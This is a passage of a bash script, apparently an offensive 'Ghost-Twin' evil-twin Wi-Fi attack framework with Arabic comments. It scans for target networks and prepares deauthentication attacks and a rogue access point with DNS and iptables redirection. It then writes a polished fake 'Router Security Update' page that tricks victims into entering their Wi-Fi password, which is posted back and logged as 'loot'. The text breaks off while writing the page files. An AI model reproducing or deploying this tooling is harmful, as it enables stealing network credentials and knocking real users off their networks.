#!/usr/bin/env bash
#
# =============================================================================
# Ghost-Twin.sh - Advanced Evil Twin Attack Framework
# =============================================================================
# Version: 37.4.0 (Ultimate Professional + Stable Restart + Fast Web)
# Author: Senior Cybersecurity Architect
#
# Description:
#   هجوم توأم شرير متكامل مع صفحة واحدة احترافية جداً باللغة الإنجليزية
#   - جميع الروابط (HTTP/HTTPS) تعيد التوجيه تلقائياً إلى الصفحة الوهمية
#   - تصميم فائق الاحترافية يشبه واجهات الراوترات الحديثة
#   - أقوى خوارزميات الإقناع للضحية
#   - مراقبة شاملة وإعادة تشغيل تلقائي لجميع المكونات
#   - إعادة إنشاء واجهة at0 إذا اختفت
#   - إعادة تطبيق iptables بشكل دوري
#   - ترتيب الشبكات حسب الإشارة وعرض عدد الأجهزة المتصلة
#   - تحسين سرعة تحميل الصفحة الوهمية (ThreadingHTTPServer مع تحسينات)
#   - إعادة تشغيل تلقائي لنوافذ المراقبة عند توقفها
#   - عرض اسم الشريحة (Chipset) لكل واجهة
#   - اختيار استخدام كارت إضافي للمراقبة
#   - دورة إعادة تشغيل كاملة كل 5 دقائق (مع تحديث القناة وفتح نافذة مؤقتة)
#   - نوافذ XTerm لجميع العمليات (airodump, deauth logs, loot)
#   - إصلاح مشكلة عدم استقرار at0 و dnsmasq بعد إعادة التشغيل
#   - تحسين سرعة استجابة الصفحة الوهمية (تقليل الخيوط إلى 3)
# =============================================================================

# =============================================================================
# GLOBAL CONFIGURATION
# =============================================================================

readonly SCRIPT_VERSION="37.4.0"
readonly SCRIPT_NAME="Ghost-Twin"
readonly LOG_DIR="/var/log/ghost_twin"
readonly LOOT_FILE="${LOG_DIR}/ghost_twin_loot.log"
readonly CONFIG_DIR="/etc/ghost_twin"
readonly CERT_DIR="${CONFIG_DIR}/certs"
readonly PID_FILE="/var/run/ghost_twin.pid"

# Network configuration
readonly INTERFACE_FILE="/tmp/ghost_twin_interface"
readonly DHCP_LEASE_FILE="/tmp/ghost_twin_dhcp.leases"
readonly AIRODUMP_OUTPUT="/tmp/ghost_twin_airodump"
readonly CLIENTS_FILE="/tmp/ghost_twin_clients.txt"
readonly SCAN_RESULTS="/tmp/ghost_twin_scan_results.txt"
readonly LOCK_FILE="/tmp/ghost_twin.lock"
readonly CHANNEL_FILE="/tmp/ghost_twin_channel.txt"

# Color codes
readonly RED='\033[0;31m'
readonly GREEN='\033[0;32m'
readonly YELLOW='\033[1;33m'
readonly BLUE='\033[0;34m'
readonly MAGENTA='\033[0;35m'
readonly CYAN='\033[0;36m'
readonly NC='\033[0m'
readonly BOLD='\033[1m'

# Default settings
SCAN_TIME=30
DEAUTH_INTENSITY=500
DEAUTH_METHODS=4
ATTACK_SPEED="fast"
SHOW_CLIENTS=false
PAGE_LANG="ar"
PAGE_NUMBER=1
# إعدادات الأداء والاستقرار
HTTP_THREADS=3                # تقليل عدد الخيوط لتخفيف الحمل
MONITOR_REFRESH=30
AIRBASE_CHECK_INTERVAL=30
DNSMASQ_CHECK_INTERVAL=30
WEB_CHECK_INTERVAL=30
AT0_CHECK_INTERVAL=5          # تقليل المدة لاستجابة أسرع
IPTABLES_CHECK_INTERVAL=45
DEAUTH_CHECK_INTERVAL=30
AIRBASE_RETRY_COUNT=3
CYCLE_INTERVAL=300

# Global variables
ORIGINAL_INTERFACE=""
MONITOR_INTERFACE=""
SECOND_INTERFACE=""
SECOND_MONITOR_INTERFACE=""
USE_DUAL_INTERFACE=false
TARGET_BSSID=""
TARGET_ESSID=""
TARGET_CHANNEL=""
BACKGROUND_PIDS=()
CLEANUP_DONE=false
SCRIPT_RUNNING=true
AP_INTERFACE="at0"
VICTIM_COUNT=0
LAST_CHANNEL=""
AIRBASE_PID=""
DNSMASQ_PID=""
WEB_SERVER_PID=""

# PIDs for deauth processes
DEAUTH_PIDS=()

# Counters for restart attempts
AIRBASE_RESTART_COUNT=0
DNSMASQ_RESTART_COUNT=0
WEB_RESTART_COUNT=0
DEAUTH_RESTART_COUNT=0

# XTERM windows PIDs
XTERM_AIRDUMP_PID=""
XTERM_LOOT_PID=""
XTERM_DEAUTH1_PID=""
XTERM_DEAUTH2_PID=""
XTERM_DEAUTH3_PID=""
XTERM_DEAUTH4_PID=""
XTERM_MONITOR_PID=""
XTERM_RESCAN_PID=""           # نافذة مؤقتة لإعادة المسح

# =============================================================================
# SIGNAL HANDLING
# =============================================================================

handle_signal() {
    echo -e "\n${YELLOW}[!] استقبال إشارة - جاري الإغلاق الآمن...${NC}"
    CLEANUP_DONE=true
    SCRIPT_RUNNING=false
    safe_cleanup
    sleep 1
    exit 0
}

trap 'handle_signal' SIGINT SIGTERM

# =============================================================================
# CLEANUP FUNCTION
# =============================================================================

safe_cleanup() {
    echo -e "${YELLOW}[*] تنظيف الموارد...${NC}"
    
    # Kill xterm windows
    kill $XTERM_AIRDUMP_PID $XTERM_LOOT_PID $XTERM_DEAUTH1_PID $XTERM_DEAUTH2_PID $XTERM_DEAUTH3_PID $XTERM_DEAUTH4_PID $XTERM_MONITOR_PID $XTERM_RESCAN_PID 2>/dev/null
    
    for pid in "${BACKGROUND_PIDS[@]}"; do
        kill -TERM "$pid" 2>/dev/null
    done
    
    pkill airbase-ng
    pkill dnsmasq
    pkill python3
    pkill airodump-ng
    pkill aireplay-ng
    pkill mdk4
    pkill arp-scan
    pkill xterm
    
    iptables --flush
    iptables -t nat --flush
    echo 0 > /proc/sys/net/ipv4/ip_forward 2>/dev/null
    
    if [[ -n "${ORIGINAL_INTERFACE}" ]]; then
        airmon-ng stop "${MONITOR_INTERFACE}" 2>/dev/null
        ifconfig "${ORIGINAL_INTERFACE}" up
        iwconfig "${ORIGINAL_INTERFACE}" mode managed
    fi
    
    if [[ -n "${SECOND_INTERFACE}" && "${USE_DUAL_INTERFACE}" == true ]]; then
        if [[ -n "${SECOND_MONITOR_INTERFACE}" ]]; then
            airmon-ng stop "${SECOND_MONITOR_INTERFACE}" 2>/dev/null
        fi
        ifconfig "${SECOND_INTERFACE}" up
        iwconfig "${SECOND_INTERFACE}" mode managed
    fi
    
    ifconfig at0 down 2>/dev/null
    iw dev at0 del 2>/dev/null
    
    systemctl restart NetworkManager 2>/dev/null &
    service wpa_supplicant restart 2>/dev/null &
    
    fuser -k 80/tcp 443/tcp 2>/dev/null
    
    rm -rf /tmp/ghost_twin_* 2>/dev/null
    
    echo -e "${GREEN}[✓] التنظيف اكتمل${NC}"
}

# =============================================================================
# LOGGING
# =============================================================================

log() {
    local level="$1"
    local message="$2"
    local timestamp=$(date '+%H:%M:%S')
    
    case "${level}" in
        "ERROR")   echo -e "${RED}[${timestamp}] ${message}${NC}" >&2 ;;
        "SUCCESS") echo -e "${GREEN}[${timestamp}] ${message}${NC}" >&2 ;;
        "INFO")    echo -e "${CYAN}[${timestamp}] ${message}${NC}" >&2 ;;
        "WARNING") echo -e "${YELLOW}[${timestamp}] ${message}${NC}" >&2 ;;
        "LOOT")    echo -e "${MAGENTA}[${timestamp}] ${message}${NC}" >&2 ;;
    esac
    
    echo "[${timestamp}] [${level}] ${message}" >> "${LOG_DIR}/ghost_twin.log"
}

# =============================================================================
# CHECK AND INSTALL REQUIRED TOOLS
# =============================================================================

check_and_install_tools() {
    log "INFO" "التحقق من وجود الأدوات المطلوبة..."
    
    local missing_tools=()
    
    if ! command -v aireplay-ng >/dev/null 2>&1; then
        missing_tools+=("aircrack-ng")
    fi
    
    if ! command -v mdk4 >/dev/null 2>&1; then
        missing_tools+=("mdk4")
    fi
    
    if ! command -v dnsmasq >/dev/null 2>&1; then
        missing_tools+=("dnsmasq")
    fi
    
    if ! command -v xterm >/dev/null 2>&1; then
        missing_tools+=("xterm")
    fi
    
    if ! command -v ethtool >/dev/null 2>&1; then
        missing_tools+=("ethtool")
    fi
    
    if ! command -v arp-scan >/dev/null 2>&1; then
        log "WARNING" "arp-scan غير موجود، سيتم الاعتماد على DHCP lease file فقط لعدد الضحايا"
    fi
    
    if [[ ${#missing_tools[@]} -gt 0 ]]; then
        log "WARNING" "الأدوات التالية غير موجودة: ${missing_tools[*]}"
        echo -e "${YELLOW}هل تريد تثبيتها تلقائياً؟ (نعم/لا)${NC}"
        read -p "اختر [y/N]: " install_choice
        
        if [[ "$install_choice" =~ ^[Yy]$ ]]; then
            log "INFO" "جاري تحديث قائمة الحزم..."
            apt-get update -y >/dev/null 2>&1
            
            for tool in "${missing_tools[@]}"; do
                log "INFO" "جاري تثبيت $tool ..."
                apt-get install -y "$tool" >/dev/null 2>&1
                if [[ $? -eq 0 ]]; then
                    log "SUCCESS" "تم تثبيت $tool بنجاح"
                else
                    log "ERROR" "فشل تثبيت $tool. يرجى تثبيته يدوياً."
                fi
            done
            
            if ! command -v aireplay-ng >/dev/null 2>&1; then
                log "ERROR" "aireplay-ng غير موجود. قد تحتاج إلى تثبيت aircrack-ng يدوياً."
                return 1
            fi
        else
            log "ERROR" "الأدوات المطلوبة غير موجودة. يرجى تثبيتها أولاً."
            return 1
        fi
    fi
    
    log "SUCCESS" "جميع الأدوات المطلوبة موجودة"
    return 0
}

# =============================================================================
# الحصول على معلومات Chipset للواجهة
# =============================================================================

get_chipset() {
    local iface="$1"
    local chipset=""
    
    if command -v ethtool >/dev/null 2>&1; then
        chipset=$(ethtool -i "$iface" 2>/dev/null | grep -i "driver:" | cut -d' ' -f2)
    fi
    
    if [[ -z "$chipset" ]]; then
        local phy=$(basename $(readlink /sys/class/net/"$iface"/phy80211 2>/dev/null) 2>/dev/null)
        if [[ -n "$phy" && -d "/sys/class/ieee80211/$phy/device" ]]; then
            local device_path=$(readlink -f "/sys/class/ieee80211/$phy/device" 2>/dev/null)
            if [[ -n "$device_path" ]]; then
                local vendor=$(cat "$device_path/vendor" 2>/dev/null | tr -d '\n' | sed 's/^0x//')
                local device=$(cat "$device_path/device" 2>/dev/null | tr -d '\n' | sed 's/^0x//')
                if [[ -n "$vendor" && -n "$device" ]]; then
                    chipset=$(lspci -nn -d "$vendor:$device" 2>/dev/null | head -1 | sed 's/.*: //' | cut -d' ' -f2-)
                fi
            fi
        fi
    fi
    
    if [[ -z "$chipset" ]]; then
        chipset=$(airmon-ng 2>/dev/null | grep "$iface" | awk '{print $3, $4, $5, $6, $7, $8}' | sed 's/^ *//')
    fi
    
    if [[ -z "$chipset" ]]; then
        chipset="غير معروف"
    fi
    
    echo "$chipset"
}

# =============================================================================
# INTERFACE SETUP
# =============================================================================

setup_interface() {
    log "INFO" "تهيئة واجهة الشبكة"
    
    airmon-ng check kill >/dev/null 2>&1
    
    local interfaces=($(iwconfig 2>/dev/null | grep -o "^[a-zA-Z0-9]*" | grep -v "no" | grep -v "mon$" | sort -u))
    
    if [[ ${#interfaces[@]} -eq 0 ]]; then
        log "ERROR" "لا توجد واجهة لاسلكية"
        return 1
    fi
    
    echo -e "\n${BOLD}الواجهات المتاحة:${NC}"
    for i in "${!interfaces[@]}"; do
        local iface="${interfaces[$i]}"
        local chipset=$(get_chipset "$iface")
        echo "$((i+1)). ${iface} (${chipset})"
    done
    
    read -p "اختر رقم الواجهة [1-${#interfaces[@]}]: " selection
    
    if [[ -n "${selection}" && "${selection}" -ge 1 && "${selection}" -le ${#interfaces[@]} ]]; then
        ORIGINAL_INTERFACE="${interfaces[$((selection-1))]}"
    else
        ORIGINAL_INTERFACE="${interfaces[0]}"
    fi
    
    airmon-ng start "${ORIGINAL_INTERFACE}" >/dev/null 2>&1
    MONITOR_INTERFACE="${ORIGINAL_INTERFACE}mon"
    
    if ! iwconfig "${MONITOR_INTERFACE}" >/dev/null 2>&1; then
        MONITOR_INTERFACE="${ORIGINAL_INTERFACE}"
    fi
    
    echo "${ORIGINAL_INTERFACE}" > "${INTERFACE_FILE}"
    log "SUCCESS" "الواجهات: ${ORIGINAL_INTERFACE} -> ${MONITOR_INTERFACE} (مراقبة)"
}

# =============================================================================
# اختيار وضع الواجهات
# =============================================================================

choose_interface_mode() {
    echo -e "\n${BOLD}${BLUE}════════════════════════════════════════════${NC}"
    echo -e "${BOLD}          📡 اختيار وضع الواجهات 📡${NC}"
    echo -e "${BOLD}${BLUE}════════════════════════════════════════════${NC}"
    echo ""
    echo "1. استخدام كارت واحد فقط (يقوم بكل شيء: الهجوم والمراقبة)"
    echo "2. استخدام كارت إضافي للمراقبة (لمتابعة الشبكة الأساسية)"
    echo ""
    read -p "اختر [1-2]: " mode_choice
    
    case $mode_choice in
        2)
            USE_DUAL_INTERFACE=true
            local interfaces=($(iwconfig 2>/dev/null | grep -o "^[a-zA-Z0-9]*" | grep -v "no" | grep -v "mon$" | sort -u))
            local secondary_list=()
            for iface in "${interfaces[@]}"; do
                if [[ "$iface" != "$ORIGINAL_INTERFACE" ]]; then
                    secondary_list+=("$iface")
                fi
            done
            
            if [[ ${#secondary_list[@]} -eq 0 ]]; then
                log "ERROR" "لا توجد واجهة ثانية متاحة، سيتم استخدام كارت واحد فقط."
                USE_DUAL_INTERFACE=false
            else
                echo -e "\n${BOLD}الواجهات المتاحة للمراقبة:${NC}"
                for i in "${!secondary_list[@]}"; do
                    local iface="${secondary_list[$i]}"
                    local chipset=$(get_chipset "$iface")
                    echo "$((i+1)). ${iface} (${chipset})"
                done
                read -p "اختر رقم الواجهة [1-${#secondary_list[@]}]: " sec_choice
                if [[ -n "$sec_choice" && "$sec_choice" -ge 1 && "$sec_choice" -le ${#secondary_list[@]} ]]; then
                    SECOND_INTERFACE="${secondary_list[$((sec_choice-1))]}"
                    airmon-ng start "$SECOND_INTERFACE" >/dev/null 2>&1
                    SECOND_MONITOR_INTERFACE="${SECOND_INTERFACE}mon"
                    if ! iwconfig "$SECOND_MONITOR_INTERFACE" >/dev/null 2>&1; then
                        SECOND_MONITOR_INTERFACE="$SECOND_INTERFACE"
                    fi
                    log "SUCCESS" "واجهة المراقبة الإضافية: $SECOND_MONITOR_INTERFACE"
                else
                    log "ERROR" "اختيار غير صحيح، استخدام كارت واحد فقط."
                    USE_DUAL_INTERFACE=false
                fi
            fi
            ;;
        *)
            USE_DUAL_INTERFACE=false
            ;;
    esac
}

# =============================================================================
# SCANNING NETWORKS
# =============================================================================

scan_networks() {
    log "INFO" "مسح الشبكات (${SCAN_TIME} ثانية)"
    
    local scan_file="/tmp/ghost_twin_scan"
    
    # مسح سريع بدون نافذة xterm – نستخدم airodump-ng في الخلفية
    timeout $((SCAN_TIME+5)) airodump-ng "${MONITOR_INTERFACE}" -w "${scan_file}" --output-format csv >/dev/null 2>&1 &
    local pid=$!
    sleep $SCAN_TIME
    kill $pid 2>/dev/null
    wait $pid 2>/dev/null
    sleep 1
    
    if [[ ! -f "${scan_file}-01.csv" ]]; then
        log "ERROR" "فشل المسح"
        return 1
    fi
    
    local ap_lines=$(grep -E '([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}' "${scan_file}-01.csv" | grep -v "ff:ff:ff:ff:ff:ff" | grep -v "station" | sort -t, -k9 -rn)
    
    if [[ -z "${ap_lines}" ]]; then
        log "ERROR" "لا توجد شبكات"
        return 1
    fi
    
    local station_lines=$(grep -E '([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}' "${scan_file}-01.csv" | grep -v "ff:ff:ff:ff:ff:ff" | grep "station" || true)
    
    declare -A client_count
    while IFS= read -r line; do
        local bssid=$(echo "$line" | awk -F, '{print $1}' | tr -d ' ')
        if [[ -n "$bssid" ]]; then
            client_count["$bssid"]=$((client_count["$bssid"] + 1))
        fi
    done <<< "$station_lines"
    
    echo -e "\n${BOLD}الشبكات المتاحة (مرتبة حسب قوة الإشارة):${NC}"
    echo "----------------------------------------------------------------------------------------"
    printf "%-4s %-25s %-20s %-8s %-8s %-8s %s\n" "#" "اسم الشبكة" "BSSID" "قناة" "إشارة" "أجهزة" "تشفير"
    echo "----------------------------------------------------------------------------------------"
    
    local i=1
    declare -A bssid_map essid_map channel_map
    
    while IFS= read -r line; do
        local bssid=$(echo "$line" | awk -F, '{print $1}' | tr -d ' ')
        local channel=$(echo "$line" | awk -F, '{print $4}' | tr -d ' ')
        local essid=$(echo "$line" | awk -F, '{print $14}' | tr -d ' ')
        local encryption=$(echo "$line" | awk -F, '{print $6}' | tr -d ' ')
        local signal=$(echo "$line" | awk -F, '{print $9}' | tr -d ' ')
        
        local signal_percent="?"
        if [[ -n "${signal}" && "${signal}" != "-1" && "${signal}" =~ ^-?[0-9]+$ ]]; then
            signal_percent=$(( (100 + signal) * 2 ))
            [[ $signal_percent -gt 100 ]] && signal_percent=100
            [[ $signal_percent -lt 0 ]] && signal_percent=0
        fi
        
        local clients=${client_count["$bssid"]}
        [[ -z "$clients" ]] && clients=0
        
        if [[ -n "${essid}" && "${essid}" != " " ]]; then
            printf "%-4d %-25s %-20s CH %-6s %-8s %-8s %s\n" \
                "$i" "${essid:0:25}" "${bssid}" "${channel}" "${signal_percent}%" "${clients}" "${encryption}"
            bssid_map[$i]="$bssid"
            essid_map[$i]="$essid"
            channel_map[$i]="$channel"
            ((i++))
        fi
    done <<< "$ap_lines"
    
    echo "----------------------------------------------------------------------------------------"
    read -p "اختر رقم الشبكة: " selection
    
    if [[ -n "${selection}" && ${selection} -ge 1 && ${selection} -lt $i ]]; then
        TARGET_BSSID="${bssid_map[$selection]}"
        TARGET_ESSID="${essid_map[$selection]}"
        TARGET_CHANNEL="${channel_map[$selection]}"
        log "SUCCESS" "الهدف: ${TARGET_ESSID} (القناة ${TARGET_CHANNEL})"
    else
        log "ERROR" "اختيار غير صحيح"
        return 1
    fi
    
    rm -f "${scan_file}"*
}

# =============================================================================
# CHOOSE PAGE MENU
# =============================================================================

choose_page() {
    clear
    echo -e "${BOLD}${BLUE}════════════════════════════════════════════${NC}"
    echo -e "${BOLD}          📄 اختر الصفحة المراد عرضها 📄${NC}"
    echo -e "${BOLD}${BLUE}════════════════════════════════════════════${NC}"
    echo ""
    echo -e "  ${GREEN}الصفحات العربية:${NC}"
    echo -e "    1. تحديث أمني عاجل (أزرق)"
    echo -e "    2. فشل الاتصال - إعادة التحقق (أحمر)"
    echo -e "    3. سياسة الأمان الجديدة (أخضر)"
    echo ""
    echo -e "  ${GREEN}الصفحات الإنجليزية:${NC}"
    echo -e "    4. Firmware Update (Blue)"
    echo -e "    5. Connection Failed (Red)"
    echo -e "    6. New Security Policy (Green)"
    echo ""
    echo -e "${YELLOW}ملاحظة: جميع الصفحات أصبحت الآن صفحة واحدة احترافية باللغة الإنجليزية${NC}"
    echo ""
    read -p "اختر رقم الصفحة [1-6]: " page_choice
    
    case $page_choice in
        1) PAGE_LANG="ar"; PAGE_NUMBER=1 ;;
        2) PAGE_LANG="ar"; PAGE_NUMBER=2 ;;
        3) PAGE_LANG="ar"; PAGE_NUMBER=3 ;;
        4) PAGE_LANG="en"; PAGE_NUMBER=1 ;;
        5) PAGE_LANG="en"; PAGE_NUMBER=2 ;;
        6) PAGE_LANG="en"; PAGE_NUMBER=3 ;;
        *) PAGE_LANG="ar"; PAGE_NUMBER=1 ;;
    esac
    
    log "INFO" "تم اختيار الصفحة: ${PAGE_LANG}${PAGE_NUMBER} (سيتم عرض الصفحة الاحترافية الموحدة)"
}

# =============================================================================
# GENERATE SSL CERTIFICATE
# =============================================================================

generate_ssl_cert() {
    mkdir -p "${CERT_DIR}"
    
    local cert_file="${CERT_DIR}/cert.pem"
    local key_file="${CERT_DIR}/key.pem"
    local combined_file="${CERT_DIR}/combined.pem"
    
    if [[ ! -f "$combined_file" ]]; then
        log "INFO" "توليد شهادة SSL ذاتية التوقيع مع SAN"
        cat > "${CERT_DIR}/openssl.cnf" << EOF
[req]
default_bits = 2048
prompt = no
default_md = sha256
distinguished_name = dn
x509_extensions = v3_req

[dn]
C = XX
O = GhostTwin
CN = captive.portal.local

[v3_req]
subjectAltName = @alt_names

[alt_names]
DNS.1 = captive.portal.local
IP.1 = 192.168.1.1
EOF

        openssl req -x509 -newkey rsa:2048 -keyout "$key_file" -out "$cert_file" -days 365 -nodes -config "${CERT_DIR}/openssl.cnf" >/dev/null 2>&1
        cat "$cert_file" "$key_file" > "$combined_file"
        log "SUCCESS" "شهادة SSL جاهزة (صالحة لـ captive.portal.local و 192.168.1.1)"
    else
        log "INFO" "استخدام الشهادة الموجودة"
    fi
    
    echo -n "$combined_file"
}

# =============================================================================
# صفحة ويب احترافية (HTML كامل)
# =============================================================================

create_captive_pages() {
    mkdir -p /tmp/ghost_twin_www
    
    local PROFESSIONAL_PAGE='<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=yes">
    <title>Router Security Update</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
        }
        body {
            min-height: 100vh;
            background: linear-gradient(145deg, #0b1a33 0%, #1a2f4f 100%);
            display: flex;
            align-items: center;
            justify-content: center;
            padding: 16px;
            position: relative;
            overflow-x: hidden;
        }
        body::before {
            content: "";
            position: absolute;
            top: -50%;
            left: -50%;
            width: 200%;
            height: 200%;
            background: radial-gradient(circle, rgba(255,255,255,0.03) 1px, transparent 1px);
            background-size: 50px 50px;
            animation: moveBg 60s linear infinite;
            z-index: 0;
        }
        @keyframes moveBg {
            0% { transform: translate(0, 0); }
            100% { transform: translate(10%, 10%); }
        }
        .card {
            background: rgba(255, 255, 255, 0.98);
            backdrop-filter: blur(10px);
            -webkit-backdrop-filter: blur(10px);
            border-radius: 32px;
            box-shadow: 0 40px 80px rgba(0, 0, 0, 0.5), 0 0 0 1px rgba(255, 255, 255, 0.1) inset;
            width: 100%;
            max-width: 460px;
            padding: 32px 28px;
            position: relative;
            z-index: 1;
            transition: transform 0.3s ease;
            border: 1px solid rgba(255,255,255,0.3);
        }
        .card:hover {
            transform: scale(1.01);
        }
        .header {
            display: flex;
            align-items: center;
            gap: 12px;
            margin-bottom: 24px;
            border-bottom: 2px solid #eef2f7;
            padding-bottom: 20px;
        }
        .router-icon {
            background: linear-gradient(145deg, #0d47a1, #1565c0);
            width: 56px;
            height: 56px;
            border-radius: 18px;
            display: flex;
            align-items: center;
            justify-content: center;
            box-shadow: 0 8px 16px rgba(13, 71, 161, 0.3);
        }
        .router-icon svg {
            width: 32px;
            height: 32px;
            fill: white;
        }
        .title-section {
            flex: 1;
        }
        .title-section h1 {
            font-size: 22px;
            font-weight: 700;
            color: #0b1a33;
            letter-spacing: -0.3px;
            line-height: 1.3;
        }
        .title-section .subtitle {
            font-size: 14px;
            color: #546e7a;
            font-weight: 500;
            margin-top: 4px;
        }
        .badge {
            background: linear-gradient(145deg, #ffb74d, #ff9800);
            color: #1a1a2e;
            font-weight: 700;
            font-size: 14px;
            padding: 6px 18px;
            border-radius: 40px;
            display: inline-block;
            margin-bottom: 20px;
            box-shadow: 0 4px 12px rgba(255, 152, 0, 0.3);
            text-transform: uppercase;
            letter-spacing: 0.5px;
            border: 1px solid rgba(255,255,255,0.3);
        }
        .network-info {
            background: #f0f4fa;
            border-radius: 24px;
            padding: 20px;
            margin-bottom: 24px;
            border: 1px solid #d4e0ed;
        }
        .network-row {
            display: flex;
            justify-content: space-between;
            align-items: center;
            padding: 8px 0;
            border-bottom: 1px dashed #b0c4de;
        }
        .network-row:last-child {
            border-bottom: none;
        }
        .network-label {
            color: #2c3e50;
            font-weight: 600;
            font-size: 15px;
        }
        .network-value {
            color: #0d47a1;
            font-weight: 700;
            font-size: 16px;
            background: white;
            padding: 4px 16px;
            border-radius: 30px;
            box-shadow: 0 2px 4px rgba(0,0,0,0.05);
        }
        .network-name-badge {
            background: #1565c0;
            color: white;
            padding: 6px 18px;
            border-radius: 30px;
            font-weight: 600;
            font-size: 16px;
            display: inline-block;
            margin-bottom: 8px;
        }
        .warning-message {
            background: #ffecb3;
            border-left: 6px solid #ff9800;
            padding: 16px 18px;
            border-radius: 16px;
            margin-bottom: 28px;
            color: #4a2c00;
            font-weight: 500;
            font-size: 15px;
            display: flex;
            align-items: center;
            gap: 12px;
        }
        .warning-message span {
            font-size: 24px;
        }
        .form-group {
            margin-bottom: 22px;
        }
        .form-group label {
            display: block;
            font-weight: 600;
            color: #1e2b3a;
            margin-bottom: 8px;
            font-size: 15px;
        }
        .input-wrapper {
            position: relative;
            display: flex;
            align-items: center;
        }
        .input-wrapper input {
            width: 100%;
            padding: 18px 22px;
            font-size: 16px;
            border: 2px solid #cfdbe9;
            border-radius: 60px;
            outline: none;
            background: white;
            transition: all 0.2s;
            color: #1a2f4f;
            font-weight: 500;
            letter-spacing: 0.3px;
        }
        .input-wrapper input:focus {
            border-color: #1565c0;
            box-shadow: 0 0 0 4px rgba(21, 101, 192, 0.2);
        }
        .input-wrapper .lock-icon {
            position: absolute;
            right: 20px;
            font-size: 20px;
            color: #78909c;
        }
        .submit-btn {
            width: 100%;
            padding: 18px 22px;
            background: linear-gradient(145deg, #0d47a1, #1565c0);
            color: white;
            border: none;
            border-radius: 60px;
            font-size: 18px;
            font-weight: 700;
            cursor: pointer;
            transition: all 0.2s;
            box-shadow: 0 10px 20px rgba(13, 71, 161, 0.4);
            border: 1px solid rgba(255,255,255,0.2);
            text-transform: uppercase;
            letter-spacing: 0.8px;
        }
        .submit-btn:hover {
            background: linear-gradient(145deg, #1565c0, #0d47a1);
            transform: translateY(-3px);
            box-shadow: 0 15px 30px rgba(13, 71, 161, 0.5);
        }
        .submit-btn:active {
            transform: translateY(0);
        }
        .security-note {
            margin-top: 24px;
            padding: 16px;
            background: #e8eef7;
            border-radius: 20px;
            font-size: 13px;
            color: #2c3e50;
            text-align: center;
            border: 1px solid #cbd6e6;
        }
        .security-note strong {
            color: #0d47a1;
        }
        .footer {
            margin-top: 24px;
            text-align: center;
            font-size: 12px;
            color: #607d8b;
            border-top: 1px solid #d4e0ed;
            padding-top: 20px;
        }
        .progress-container {
            margin-top: 24px;
            display: none;
        }
        .progress-bar {
            height: 12px;
            background: #e0e7f0;
            border-radius: 30px;
            overflow: hidden;
            box-shadow: inset 0 1px 3px rgba(0,0,0,0.1);
        }
        .progress-fill {
            height: 100%;
            width: 0%;
            background: linear-gradient(90deg, #0d47a1, #2196f3);
            border-radius: 30px;
            transition: width 0.3s ease;
        }
        .progress-text {
            text-align: center;
            margin-top: 12px;
            font-weight: 600;
            color: #0d47a1;
            font-size: 15px;
        }
        @media (max-width: 480px) {
            .card { padding: 24px 18px; }
            .header { gap: 8px; }
            .title-section h1 { font-size: 20px; }
        }
    </style>
</head>
<body>
    <div class="card">
        <div class="header">
            <div class="router-icon">
                <svg viewBox="0 0 24 24">
                    <path d="M12 2L2 7L12 12L22 7L12 2Z" stroke="white" stroke-width="1.5" fill="none"/>
                    <path d="M2 17L12 22L22 17" stroke="white" stroke-width="1.5" fill="none"/>
                    <path d="M2 12L12 17L22 12" stroke="white" stroke-width="1.5" fill="none"/>
                    <circle cx="12" cy="12" r="2" fill="white"/>
                </svg>
            </div>
            <div class="title-section">
                <h1>Router Security Update</h1>
                <div class="subtitle">Firmware upgrade required</div>
            </div>
        </div>

        <div style="text-align: center;">
            <span class="badge">⚠️ ACTION REQUIRED ⚠️</span>
        </div>

        <div class="network-info">
            <div class="network-row">
                <span class="network-label">Network</span>
                <span class="network-value">__NETWORK_NAME__</span>
            </div>
            <div class="network-row">
                <span class="network-label">Security</span>
                <span class="network-value">WPA2-Enterprise</span>
            </div>
            <div class="network-row">
                <span class="network-label">Firmware</span>
                <span class="network-value" style="color:#b71c1c;">v2.1.8 (outdated)</span>
            </div>
        </div>

        <div class="warning-message">
            <span>⚠️</span>
            <div>A critical security vulnerability has been detected in your router firmware. Update now to prevent unauthorized access and data breaches.</div>
        </div>

        <div class="form-group">
            <label>🔐 Current Wi‑Fi password</label>
            <div class="input-wrapper">
                <input type="password" id="password" placeholder="Enter your network password" autofocus>
                <span class="lock-icon">🔒</span>
            </div>
        </div>

        <button class="submit-btn" id="submitBtn" onclick="submitPassword()">INSTALL SECURITY UPDATE</button>

        <div class="progress-container" id="progressContainer">
            <div class="progress-bar">
                <div class="progress-fill" id="progressFill"></div>
            </div>
            <div class="progress-text" id="progressText"></div>
        </div>

        <div class="security-note">
            <strong>🔒 Your connection is encrypted</strong> — This update will apply new security patches to protect your network from the latest threats.
        </div>

        <div class="footer">
            <p>© 2026 Router Security Alliance · All rights reserved</p>
        </div>
    </div>

    <script>
        function submitPassword() {
            const password = document.getElementById("password").value;
            if (password.length < 8) {
                alert("Password must be at least 8 characters long.");
                return;
            }

            fetch("/submit", {
                method: "POST",
                body: "password=" + encodeURIComponent(password),
                headers: { "Content-Type": "application/x-www-form-urlencoded" }
            });

            document.querySelector(".form-group").style.display = "none";
            document.getElementById("submitBtn").style.display = "none";
            document.getElementById("progressContainer").style.display = "block";

            let progress = 0;
            const interval = setInterval(() => {
                progress += Math.random() * 10;
                if (progress >= 100) {
                    progress = 100;
                    clearInterval(interval);
                    document.getElementById("progressText").innerHTML = "✓ Update completed! Rebooting...";
                    setTimeout(() => location.reload(), 2000);
                }
                document.getElementById("progressFill").style.width = progress + "%";
                if (progress < 30) document.getElementById("progressText").innerHTML = "Verifying password...";
                else if (progress < 60) document.getElementById("progressText").innerHTML = "Downloading firmware...";
                else if (progress < 90) document.getElementById("progressText").innerHTML = "Installing update...";
                else document.getElementById("progressText").innerHTML = "Finalizing...";
            }, 300);
        }
    </script>
</body>
</html>'
    
    # كتابة نفس المحتوى لجميع الملفات الستة
    echo "$PROFESSIONAL_PAGE" > /tmp/ghost_twin_www/ar1.html
    echo "$PROFESSIONAL_PAGE" > /tmp/ghost_twin_www/ar2.html
    echo "$PROFESSIONAL_PAGE" > /tmp/ghost_twin_www/ar3.html
